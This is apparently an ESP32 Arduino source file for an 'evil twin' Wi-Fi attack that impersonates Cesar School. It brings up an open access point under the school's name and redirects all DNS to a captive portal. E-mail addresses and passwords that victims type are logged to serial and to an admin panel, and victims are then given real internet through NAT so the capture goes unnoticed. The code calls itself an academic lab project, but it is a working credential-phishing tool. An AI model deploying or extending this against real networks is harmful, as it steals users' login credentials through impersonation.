#include <Arduino.h>
#include <WiFi.h>
#include <esp_netif.h>
#include <esp_wifi.h>
#include <esp_idf_version.h>
#include <lwip/lwip_napt.h>

#include "config.h"
#include "estado.h"
#include "portal.h"
#include "dns_portal.h"

// ============================================================
//  EVIL TWIN + PORTAL CATIVO - Cesar School
//  ESP32 NodeMCU-32S (uma placa)
//  Variante baseada em portal: AP aberto com identidade institucional,
//  sem clonagem de rede e sem injecao de quadros 802.11.
//
//  Fluxo:
//   1. (opcional) conecta em um Wi-Fi real e ativa NAT;
//   2. sobe o AP aberto no mesmo canal do uplink;
//   3. DNS responde tudo com o IP do AP -> portal cativo;
//   4. o e-mail/senha digitados vao para o serial e para /admin;
//   5. depois da captura o DNS daquele cliente repassa consultas A reais,
//      entao ele navega de verdade (com NAT); os demais seguem no portal.
//
//  Uso academico, em laboratorio controlado e com autorizacao.
// ============================================================

String g_ssid   = ET_SSID;
int    g_canal  = ET_CANAL;
bool   g_uplink = false;
bool   g_nat    = false;

// Tentativas de NAT continuam apos o boot: a interface lwIP do AP as vezes
// so fica "up" alguns milissegundos depois do WIFI_EVENT_AP_START.
static bool           g_natPendente = false;
static unsigned long  ultimaTentativaNat = 0;
static bool           g_uplinkAtivo = false;
static unsigned long  ultimaChecagemUplink = 0;

// ------------------------------------------------------------
//  Banner e status
// ------------------------------------------------------------
static void banner() {
    Serial.println();
    Serial.println("==================================================");
    Serial.println("  PORTAL CATIVO CESAR SCHOOL  |  ESP32 NodeMCU-32S");
    Serial.println("  Projeto academico - laboratorio controlado");
    Serial.println("==================================================");
}

static void imprimirRede() {
    esp_netif_ip_info_t sta;
    esp_netif_t* staNetif = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
    Serial.println("---------------- REDE ----------------");
    Serial.printf("  STA status : %d (WL_CONNECTED=%d)\n", WiFi.status(), WL_CONNECTED);
    if (staNetif && esp_netif_get_ip_info(staNetif, &sta) == ESP_OK) {
        Serial.printf("  STA ip     : " IPSTR "\n", IP2STR(&sta.ip));
        Serial.printf("  STA gw     : " IPSTR "\n", IP2STR(&sta.gw));
        Serial.printf("  STA mask   : " IPSTR "\n", IP2STR(&sta.netmask));
    }
    Serial.printf("  AP  ip     : %s\n", WiFi.softAPIP().toString().c_str());
    Serial.printf("  DNS uplink : %s\n", WiFi.dnsIP(0).toString().c_str());
#if LWIP_STATS
    struct stats_ip_napt st;
    ip_napt_get_stats(&st);
    Serial.printf("  NAPT ativo : tcp=%d udp=%d icmp=%d total=%d\n",
                  st.nr_active_tcp, st.nr_active_udp, st.nr_active_icmp, st.nr_total);
#endif
    Serial.println("------------------------------------");
}

static void imprimirStatus() {
    Serial.println();
    Serial.println("---------------- STATUS ----------------");
    Serial.printf("  SSID      : %s\n", g_ssid.c_str());
    Serial.printf("  IP        : %s\n", WiFi.softAPIP().toString().c_str());
    Serial.printf("  canal     : %d\n", g_canal);
    Serial.printf("  uplink    : %s\n", g_uplink
                  ? WiFi.localIP().toString().c_str() : "sem uplink");
    bool uplinkOk = (WiFi.status() == WL_CONNECTED);
    Serial.printf("  NAT       : %s\n", (g_nat && uplinkOk) ? "ativo" : "inativo");
    Serial.printf("  clientes  : %d\n", WiFi.softAPgetStationNum());
    Serial.printf("  capturas  : %d\n", portalTotal());
    Serial.println("----------------------------------------");
}

// ------------------------------------------------------------
//  Uplink: conecta em um Wi-Fi real para dar internet ao AP
// ------------------------------------------------------------
static bool conectarUplink() {
    if (strlen(UP_SSID) == 0) {
        Serial.println("[UPLINK] nao configurado (portal sem internet)");
        return false;
    }

    Serial.printf("[UPLINK] conectando em \"%s\"...\n", UP_SSID);
    WiFi.mode(WIFI_STA);
    WiFi.begin(UP_SSID, UP_SENHA);

    unsigned long inicio = millis();
    while (WiFi.status() != WL_CONNECTED && millis() - inicio < UP_TIMEOUT_MS) {
        delay(250);
        Serial.print('.');
    }
    Serial.println();

    if (WiFi.status() == WL_CONNECTED) {
        Serial.printf("[UPLINK] ok ip=%s canal=%d dns=%s\n",
                      WiFi.localIP().toString().c_str(),
                      WiFi.channel(),
                      WiFi.dnsIP(0).toString().c_str());
        return true;
    }

    Serial.println("[UPLINK] falhou - seguindo sem internet");
    WiFi.disconnect(true);
    delay(100);
    return false;
}

// ------------------------------------------------------------
//  AP + NAT
// ------------------------------------------------------------
// O IDF devolve ESP_FAIL se a interface lwIP ainda nao estiver "up".
// Por isso nao basta chamar uma vez logo apos WiFi.softAP().
static bool tentarNat(bool detalhar) {
    esp_netif_t* ap = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
    if (!ap) {
        if (detalhar) Serial.println("[NAT] handle do AP nao encontrado");
        return false;
    }
    if (!esp_netif_is_netif_up(ap)) {
        if (detalhar) Serial.println("[NAT] interface do AP ainda nao esta up");
        return false;
    }

    esp_err_t err = esp_netif_napt_enable(ap);
    if (err == ESP_OK) {
        g_nat = true;
        g_natPendente = false;
        Serial.println("[NAT] ativo - clientes do AP terao internet");
        return true;
    }
    if (detalhar) {
        Serial.printf("[NAT] falhou (%s) - portal segue sem internet\n",
                      esp_err_to_name(err));
    }
    return false;
}

static void subirAP() {
    WiFi.mode(WIFI_AP_STA);
    delay(100);

    // Os 2 ultimos argumentos sao o inicio do lease e, principalmente,
    // o DNS oferecido aos clientes. Sem isso o Windows continua usando
    // 8.8.8.8/1.1.1.1 e nunca detecta o portal cativo.
    WiFi.softAPConfig(IPAddress(192, 168, 4, 1),
                      IPAddress(192, 168, 4, 1),
                      IPAddress(255, 255, 255, 0),
                      IPAddress(192, 168, 4, 2),
                      IPAddress(192, 168, 4, 1));

    bool ok = WiFi.softAP(g_ssid.c_str(),
                          (ET_SENHA[0] != '\0') ? ET_SENHA : nullptr,
                          g_canal, 0, 4);
    if (!ok) {
        Serial.println("[!] falha ao subir o AP - reinicie a placa");
        return;
    }

    if (g_uplink) {
        g_natPendente = true;
        g_uplinkAtivo = true;
        // Espera a interface do AP ficar pronta antes de ativar o NAPT.
        for (int i = 0; i < 20 && !g_nat; i++) {
            if (tentarNat(i == 19)) break;
            delay(100);
        }
    }

    // DHCP option 114 (RFC 8914) com a URL do portal.
#if ESP_IDF_VERSION >= ESP_IDF_VERSION_VAL(5, 4, 2)
    if (!WiFi.AP.enableDhcpCaptivePortal()) {
        Serial.println("[DHCP] nao consegui anunciar a URL do portal (opcao 114)");
    } else {
        Serial.printf("[DHCP] URL do portal anunciada: http://%s\n",
                      WiFi.softAPIP().toString().c_str());
    }
#endif
}

// ------------------------------------------------------------
//  Mantem o uplink vivo.
//  Em modo AP+STA o ESP32 as vezes perde a associacao com o roteador.
//  Sem isso o painel continua dizendo "NAT ativo", mas nenhum pacote
//  do cliente sai da placa.
// ------------------------------------------------------------
static void monitorarUplink() {
    if (strlen(UP_SSID) == 0) return;
    if (millis() - ultimaChecagemUplink < 2000) return;
    ultimaChecagemUplink = millis();

    bool agora = (WiFi.status() == WL_CONNECTED);

    if (agora && !g_uplinkAtivo) {
        g_uplinkAtivo = true;
        g_uplink = true;
        g_natPendente = true;
        Serial.printf("[UPLINK] reconectado ip=%s canal=%d dns=%s\n",
                      WiFi.localIP().toString().c_str(),
                      WiFi.channel(),
                      WiFi.dnsIP(0).toString().c_str());
    } else if (!agora && g_uplinkAtivo) {
        g_uplinkAtivo = false;
        Serial.println("[UPLINK] caiu - tentando reconectar...");
    }

    if (!agora) {
        // Nao e bloqueante: o portal continua respondendo enquanto tenta.
        WiFi.begin(UP_SSID, UP_SENHA);
    } else {
        // O IDF as vezes desliga o NAPT do AP quando a STA e renegociada.
        // Reafirmar e inofensivo se ja estiver ativo (a funcao nao reinicia
        // a tabela), mas garante que o cliente continue com internet.
        static unsigned long ultimaReafirmacao = 0;
        if (millis() - ultimaReafirmacao >= 5000) {
            ultimaReafirmacao = millis();
            tentarNat(false);
        }
    }
}

// ------------------------------------------------------------
//  Serial e LED
// ------------------------------------------------------------
static void tratarSerial() {
    while (Serial.available()) {
        char c = Serial.read();
        switch (c) {
            case 's': case 'S':
                imprimirStatus();
                break;
            case 'c': case 'C':
                portalLimpar();
                Serial.println("[i] capturas apagadas (hijack volta para todos)");
                break;
            case 'n': case 'N':
                imprimirRede();
                break;
            case 'r': case 'R':
                Serial.println("[NAT] reativando NAPT...");
                tentarNat(true);
                break;
            default:
                break;
        }
    }
}

static void atualizarLed() {
    static unsigned long ultimo = 0;
    static bool estado = false;

    if (portalTemCaptura()) {
        digitalWrite(ET_PINO_LED, HIGH);
        return;
    }
    if (millis() - ultimo >= 600) {
        ultimo = millis();
        estado = !estado;
        digitalWrite(ET_PINO_LED, estado ? HIGH : LOW);
    }
}

// ------------------------------------------------------------
//  setup / loop
// ------------------------------------------------------------
void setup() {
    Serial.begin(115200);
    delay(300);

    pinMode(ET_PINO_LED, OUTPUT);
    digitalWrite(ET_PINO_LED, LOW);

    banner();

    WiFi.persistent(false);
    WiFi.setSleep(false);

    // 1. uplink (se configurado)
    g_uplink = conectarUplink();

    g_ssid  = ET_SSID;
    g_canal = ET_CANAL;

    // O radio e um so: o AP precisa ficar no canal do uplink.
    if (g_uplink) {
        g_canal = WiFi.channel();
    }

    // 2. AP + NAT
    subirAP();

    // 3. DNS + portal
    dnsIniciar();
    portalIniciar();

    Serial.printf("[AP] no ar: \"%s\" (aberta), canal %d\n",
                  g_ssid.c_str(), g_canal);
    Serial.printf("[AP] portal: http://%s/\n", WiFi.softAPIP().toString().c_str());
    Serial.printf("[AP] painel : http://%s/admin?t=%s\n",
                  WiFi.softAPIP().toString().c_str(), ET_ADMIN_TOKEN);

    Serial.println();
    Serial.println("Comandos no monitor serial:");
    Serial.println("  s = status   c = limpar capturas   n = rede/NAPT");
    Serial.println("Pronto. Conecte o celular na rede e abra qualquer site.");
}

void loop() {
    monitorarUplink();
    dnsLoop();
    portalLoop();
    tratarSerial();
    atualizarLed();

    // Se o NAPT falhou no boot, tenta de novo enquanto o uplink existir.
    if (g_natPendente && !g_nat && millis() - ultimaTentativaNat >= 1000) {
        ultimaTentativaNat = millis();
        tentarNat(false);
    }
    delay(1);
}
